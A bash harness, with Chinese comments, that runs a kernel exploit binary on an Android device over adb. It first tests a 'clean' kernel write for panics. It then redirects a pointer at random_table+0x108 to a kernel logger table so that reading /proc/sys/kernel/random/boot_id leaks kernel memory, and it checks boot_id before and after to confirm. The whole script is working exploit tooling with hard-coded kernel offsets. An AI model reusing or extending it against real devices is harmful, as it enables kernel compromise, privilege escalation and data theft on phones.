#!/bin/bash
# Step1: CLEAN1 干净写自检 → Step2: 装 boot_id→loggers 读通道并验证
ADB="adb -s 192.168.31.142:5555"; BIN=/tmp/glf.d1
waitdev(){ for t in $(seq 1 40); do timeout 8 $ADB connect >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  [ -n "$U" ] && [ "$U" -gt 40 ] 2>/dev/null && { echo "  [dev] up=${U}s"; return 0; }; sleep 8; done; echo "  [dev] TIMEOUT"; return 1; }
run(){ local mode=$1; shift
  timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
  timeout 20 $ADB shell 'cd /data/local/tmp && rm -f gl12.log oZ.txt' >/dev/null 2>&1
  timeout 150 $ADB shell "cd /data/local/tmp && $* timeout 45 ./glfZ $mode > oZ.txt 2>&1; echo rc=\$?" 2>&1|tail -1
  sleep 4
  timeout 20 $ADB shell 'grep -aE "walk-sched|stamp-done|r1-single|skip-walk" gl12.log 2>/dev/null|tail -3' 2>&1; }

echo "=== Step1: CLEAN1 干净写（靶=栈内，应无 panic）==="
waitdev || exit 1
run root "G12_CLEAN1=1 G12_R1ONLY=1 G12_R1_PC_SB=0x2ff8 G12_R1_RIGHT=0 G12_TASK_FROM_CUR=1 G12_WALK_SCHED=1 G12_SKIP_TRIGGER=1"
UP=$(timeout 20 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); echo "  uptime=${UP}s"
if [ -n "$UP" ] && [ "$UP" -lt 40 ] 2>/dev/null; then echo "  [Step1] 仍 panic ⇒ 停"; exit 1; fi
echo "  [Step1] ✅ 设备存活"

echo "=== Step2: 装读通道 *(random_table+0x108)=&loggers[0][0] ==="
BEFORE=$(timeout 20 $ADB shell 'cat /proc/sys/kernel/random/boot_id 2>/dev/null' | tr -d '\r')
echo "  boot_id(before)=$BEFORE"
run root "G12_CLEAN1=1 G12_R1ONLY=1 G12_R1_PC_REL=0x2c4d990 G12_R1_RIGHT_REL=0x2ba5dc8 G12_TASK_FROM_CUR=1 G12_WALK_SCHED=1 G12_SKIP_TRIGGER=1"
AFTER=$(timeout 20 $ADB shell 'cat /proc/sys/kernel/random/boot_id 2>/dev/null' | tr -d '\r')
echo "  boot_id(after) =$AFTER"
[ "$BEFORE" != "$AFTER" ] && echo "  [Step2] ✅ 读通道生效（boot_id 内容已变）" || echo "  [Step2] ✗ 未变（需查 stamp 是否命中/写是否落地）"
